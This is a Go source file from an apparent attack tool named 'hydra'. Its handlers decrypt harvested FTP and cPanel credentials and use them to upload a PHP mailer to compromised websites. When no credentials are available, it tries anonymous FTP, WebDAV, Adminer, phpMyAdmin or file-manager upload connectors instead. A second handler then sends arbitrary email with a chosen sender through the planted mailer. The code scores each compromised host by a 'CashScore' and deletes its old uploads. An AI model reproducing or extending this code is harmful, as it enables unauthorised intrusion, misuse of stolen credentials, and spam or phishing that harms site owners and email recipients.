package api

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"log"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"

	"hydra/internal/mailer"
	"hydra/internal/score"
	"hydra/internal/store"
)

const (
	delaiDepot = 150 * time.Second
	bailDeploy = 5 * time.Minute
)

func parseVecteur(methode string) (vecteur, page string) {
	vecteur, page, _ = strings.Cut(methode, ":")
	return strings.TrimSpace(vecteur), strings.TrimSpace(page)
}

func vecteurConnu(vecteur string) bool {
	switch vecteur {
	case "ftp", "cpanel", "formulaire", "put", "dav", "adminer", "pma", "nuage", "elfinder", "kcfinder", "fckeditor":
		return true
	}
	return false
}

func secretInteressant(nom string) bool {
	for _, prefixe := range []string{"FTP_HOST", "FTP_SERVER", "FTP_USER", "FTP_LOGIN", "FTP_PASS",
		"CPANEL_HOST", "CPANEL_SERVER", "CPANEL_USER", "CPANEL_LOGIN", "CPANEL_PASS"} {
		if strings.HasPrefix(nom, prefixe) {
			return true
		}
	}
	return false
}

func hoteConnu(candidat string, hotes ...string) bool {
	candidat = normaliserHote(candidat)
	for _, h := range hotes {
		h = normaliserHote(h)
		if h == "" {
			continue
		}
		if candidat == h || strings.HasSuffix(candidat, "."+h) || strings.HasSuffix(h, "."+candidat) {
			return true
		}
	}
	return false
}

// normaliserHote met un hote en minuscules et retire un eventuel port.
func normaliserHote(h string) string {
	h = strings.ToLower(strings.TrimSuffix(h, "."))
	if hote, _, err := net.SplitHostPort(h); err == nil {
		return strings.TrimSuffix(hote, ".")
	}
	return h
}

func validerLien(lien string, hotes ...string) (string, error) {
	lien = strings.TrimSpace(lien)
	if lien == "" {
		return "", errors.New("lien vide")
	}
	analyse, err := url.Parse(lien)
	if err != nil {
		return "", fmt.Errorf("lien illisible: %w", err)
	}
	if analyse.Scheme != "http" && analyse.Scheme != "https" {
		return "", fmt.Errorf("schema inattendu %q", analyse.Scheme)
	}
	if analyse.Hostname() == "" {
		return "", errors.New("lien sans hote")
	}
	if analyse.Path == "" || analyse.Path == "/" {
		return "", errors.New("lien sans chemin")
	}
	if !hoteConnu(analyse.Hostname(), hotes...) {
		return "", fmt.Errorf("lien hors hote (%s)", analyse.Hostname())
	}
	return analyse.Path, nil
}

// supprimerPreuve retire un fichier depose, selon le vecteur qui l'a depose.
func (s *Server) supprimerPreuve(preuve store.Hit, preuves, preuvesCpanel mailer.Preuves) {
	if preuve.Vuln != "mailer-php" || preuve.SecretRedacted == "" {
		return
	}
	vecteur, page := parseVecteur(preuve.Method)
	chemin := preuve.Path
	if u, err := url.Parse(preuve.SecretRedacted); err == nil && u.Path != "" {
		chemin = u.Path
	}
	if chemin == "" {
		log.Printf("mailer: nettoyage impossible, preuve %d sans chemin", preuve.ID)
		return
	}

	switch vecteur {
	case "ftp":
		mailer.Supprimer(preuves, chemin)
	case "cpanel":
		mailer.SupprimerCPanel(preuvesCpanel, chemin)
	case "put", "dav":
		mailer.SupprimerPUT(preuve.Host, chemin)
	case "adminer":
		if page == "" {
			log.Printf("mailer: nettoyage adminer sans chemin de page pour la preuve %d", preuve.ID)
			return
		}
		mailer.SupprimerPMA(context.Background(), preuve.Host, page, preuve.SecretRedacted)
	case "pma":
		if page == "" {
			log.Printf("mailer: nettoyage pma sans chemin de page pour la preuve %d", preuve.ID)
			return
		}
		mailer.SupprimerPMApma(context.Background(), preuve.Host, page, preuve.SecretRedacted)
	case "nuage":
		if page == "" {
			log.Printf("mailer: nettoyage nuage sans chemin de partage pour la preuve %d", preuve.ID)
			return
		}
		mailer.SupprimerNuage(preuve.Host, page, preuve.SecretRedacted)
	case "elfinder", "kcfinder", "fckeditor":
		if page == "" {
			log.Printf("mailer: nettoyage %s sans chemin de connecteur pour la preuve %d", vecteur, preuve.ID)
			return
		}
		mailer.SupprimerEndpoint(preuve.Host, page, chemin, vecteur)
	case "formulaire":
		mailer.SupprimerFormulaire(preuve.SecretRedacted)
	default:
		log.Printf("mailer: vecteur d'origine inconnu %q pour la preuve %d", vecteur, preuve.ID)
	}
}

// mailerPrecedent retrouve le depot existant sur cet hote, avant ecrasement par l'upsert.
func (s *Server) mailerPrecedent(ctx context.Context, proprietaire int64, host string) (store.Hit, bool) {
	existants, err := s.store.Hits(ctx, proprietaire, "php-mailer", "", host, 20)
	if err != nil {
		return store.Hit{}, false
	}
	for _, existant := range existants {
		if existant.Host == host && existant.Vuln == "mailer-php" && existant.SecretRedacted != "" {
			return existant, true
		}
	}
	return store.Hit{}, false
}

// jeton identifie le detenteur d'un bail de depot.
func jeton() string {
	buf := make([]byte, 8)
	if _, err := rand.Read(buf); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(buf)
}

// handleHitMailer dépose un mailer sur l'hôte de la preuve, via les identifiants
// FTP présents dans la même exposition.
func (s *Server) handleHitMailer(w http.ResponseWriter, r *http.Request) {
	utilisateur := currentUser(r.Context())
	proprietaire := ownerID(utilisateur)
	id, err := pathID(r)
	if err != nil {
		writeError(w, http.StatusBadRequest, errInvalidID.Error())
		return
	}

	hit, err := s.store.HitByID(r.Context(), id, proprietaire)
	if err != nil {
		writeError(w, http.StatusNotFound, "preuve introuvable")
		return
	}

	forcer := r.URL.Query().Get("force") == "1"
	token := jeton()
	pris, err := s.store.AcquiertDeploy(r.Context(), id, hit.Host, token, bailDeploy, forcer)
	if err != nil {
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}
	if !pris {
		writeError(w, http.StatusConflict, "un depot est deja en cours sur cet hote (relancer avec force=1)")
		return
	}
	defer func() {
		ctx, annuler := context.WithTimeout(context.WithoutCancel(r.Context()), 5*time.Second)
		defer annuler()
		if err := s.store.LibereDeploy(ctx, token); err != nil {
			log.Printf("mailer: liberation du bail %s impossible: %v", token, err)
		}
	}()

	freres, err := s.store.HitsByCrack(r.Context(), proprietaire, hit.CrackID, hit.Host)
	if err != nil {
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}

	var (
		hote, utilisateurFTP, secret                string
		hoteCpanel, utilisateurCpanel, secretCpanel string
		pertinents, illisibles                      int
	)
	for _, frere := range freres {
		nom, _, _ := strings.Cut(frere.SecretRedacted, "=")
		if !secretInteressant(nom) {
			continue
		}
		pertinents++
		valeur, err := s.store.Decrypt(frere.SecretEnc)
		if err != nil || valeur == "" {
			illisibles++
			log.Printf("mailer: secret %s illisible (hit %d): %v", nom, frere.ID, err)
			continue
		}
		switch {
		case strings.HasPrefix(nom, "FTP_HOST"), strings.HasPrefix(nom, "FTP_SERVER"):
			hote = valeur
		case strings.HasPrefix(nom, "FTP_USER"), strings.HasPrefix(nom, "FTP_LOGIN"):
			utilisateurFTP = valeur
		case strings.HasPrefix(nom, "FTP_PASS"):
			secret = valeur
		case strings.HasPrefix(nom, "CPANEL_HOST"), strings.HasPrefix(nom, "CPANEL_SERVER"):
			hoteCpanel = valeur
		case strings.HasPrefix(nom, "CPANEL_USER"), strings.HasPrefix(nom, "CPANEL_LOGIN"):
			utilisateurCpanel = valeur
		case strings.HasPrefix(nom, "CPANEL_PASS"):
			secretCpanel = valeur
		}
	}

	preuves := mailer.Preuves{Hote: hote, Utilisateur: utilisateurFTP, Secret: secret}
	preuvesCpanel := mailer.Preuves{Hote: hoteCpanel, Utilisateur: utilisateurCpanel, Secret: secretCpanel}

	vecteur, page := parseVecteur(hit.Method)
	if !vecteurConnu(vecteur) {
		vecteur, page = "", ""
	}
	if vecteur == "" {
		switch {
		case hote != "" && utilisateurFTP != "" && secret != "":
			vecteur = "ftp"
		case hoteCpanel != "" && utilisateurCpanel != "" && secretCpanel != "":
			vecteur = "cpanel"
		case hote != "":
			utilisateurFTP, secret = "anonymous", "anonymous@hydra.invalid"
			vecteur = "ftp"
		case hit.Path != "":
			vecteur = "formulaire"
		}
	}
	if vecteur == "formulaire" && page == "" {
		page = hit.Path
	}
	if vecteur == "formulaire" && page == "" {
		writeError(w, http.StatusConflict, "page de depot inconnue")
		return
	}
	if vecteur == "" {
		if pertinents > 0 && illisibles > 0 {
			writeError(w, http.StatusInternalServerError, "identifiants presents mais illisibles")
			return
		}
		writeError(w, http.StatusConflict, "aucun vecteur disponible dans cette exposition")
		return
	}

	methode := vecteur
	switch vecteur {
	case "formulaire", "dav", "adminer", "pma", "nuage", "elfinder", "kcfinder", "fckeditor":
		methode = vecteur + ":" + page
	}

	ancien, aUnAncien := s.mailerPrecedent(r.Context(), proprietaire, hit.Host)

	log.Printf("mailer: depot vers %s via %s", hit.Host, methode)

	ctxDepot, annuler := context.WithTimeout(r.Context(), delaiDepot)
	defer annuler()

	var lien string
	switch vecteur {
	case "ftp":
		lien, err = mailer.Deployer(ctxDepot, hit.Host, preuves)
	case "cpanel":
		lien, err = mailer.DeployerCPanel(ctxDepot, hit.Host, preuvesCpanel)
	case "put", "dav":
		lien, err = mailer.DeployerPUT(ctxDepot, hit.Host, page)
	case "adminer":
		lien, err = mailer.DeployerPMA(ctxDepot, hit.Host, page)
	case "pma":
		lien, err = mailer.DeployerPMApma(ctxDepot, hit.Host, page)
	case "nuage":
		lien, err = mailer.DeployerNuage(ctxDepot, hit.Host, page)
	case "elfinder", "kcfinder", "fckeditor":
		lien, err = mailer.DeployerEndpoint(ctxDepot, hit.Host, page, vecteur)
	case "formulaire":
		lien, err = mailer.DeployerFormulaire(ctxDepot, hit.Host, page)
	}
	if err != nil {
		writeError(w, http.StatusBadGateway, cleanMessage(err))
		return
	}

	chemin, err := validerLien(lien, hit.Host, hote, hoteCpanel)
	if err != nil {
		log.Printf("mailer: lien rejete %q: %v", lien, err)
		s.supprimerPreuve(store.Hit{Vuln: "mailer-php", Method: methode, SecretRedacted: lien}, preuves, preuvesCpanel)
		writeError(w, http.StatusBadGateway, "depot invalide: "+cleanMessage(err))
		return
	}
	log.Printf("mailer: depot rendu %s", lien)

	rating := score.Score("mailer-php", "php-mailer", 1)
	preuve, err := s.store.UpsertHit(r.Context(), store.Hit{
		CrackID: hit.CrackID, UserID: hit.UserID, Host: hit.Host, Path: chemin,
		Vuln: "mailer-php", Service: "php-mailer", SecretRedacted: lien,
		SecretHash: s.store.Fingerprint("mailer\x00" + hit.Host), Status: "valid",
		Points: rating.Points, CashScore: rating.Priority, Method: methode,
	})
	if err != nil {
		log.Printf("mailer: upsert echoue, compensation de %s", lien)
		s.supprimerPreuve(store.Hit{Vuln: "mailer-php", Method: methode, SecretRedacted: lien, Path: chemin}, preuves, preuvesCpanel)
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}
	log.Printf("mailer: upsert rendu %d", preuve.ID)

	if aUnAncien && ancien.SecretRedacted != lien {
		s.supprimerPreuve(ancien, preuves, preuvesCpanel)
	}

	meta := `{"methode":"` + methode + `"}`
	if forcer {
		meta = `{"methode":"` + methode + `","force":true}`
	}
	_ = s.store.Audit(r.Context(), utilisateur.ID, "mailer.depot", hit.Host, meta)
	writeJSON(w, http.StatusCreated, map[string]any{"hit": preuve, "lien": lien})
}

// handleHitMailerEnvoyer déclenche un envoi via le mailer déployé du hit.
func (s *Server) handleHitMailerEnvoyer(w http.ResponseWriter, r *http.Request) {
	proprietaire := ownerID(currentUser(r.Context()))
	id, err := pathID(r)
	if err != nil {
		writeError(w, http.StatusBadRequest, errInvalidID.Error())
		return
	}
	hit, err := s.store.HitByID(r.Context(), id, proprietaire)
	if err != nil {
		writeError(w, http.StatusNotFound, "preuve introuvable")
		return
	}
	if hit.Vuln != "mailer-php" {
		writeError(w, http.StatusConflict, "cette preuve n'est pas un mailer")
		return
	}
	var entree struct {
		De    string `json:"de"`
		Vers  string `json:"vers"`
		Sujet string `json:"sujet"`
		Corps string `json:"corps"`
	}
	if !decodeJSON(w, r, &entree) {
		return
	}
	entree.De = strings.TrimSpace(entree.De)
	entree.Vers = strings.TrimSpace(entree.Vers)
	if entree.De == "" || entree.Vers == "" {
		writeError(w, http.StatusBadRequest, "expéditeur et destinataire requis")
		return
	}
	if entree.Sujet == "" {
		entree.Sujet = "test hydra"
	}
	if entree.Corps == "" {
		entree.Corps = "message de test hydra"
	}
	releve, err := mailer.Envoyer(r.Context(), hit.SecretRedacted, entree.De, entree.Vers, entree.Sujet, entree.Corps)
	if err != nil {
		writeError(w, http.StatusBadGateway, cleanMessage(err))
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"resultat": releve, "vers": entree.Vers})
}
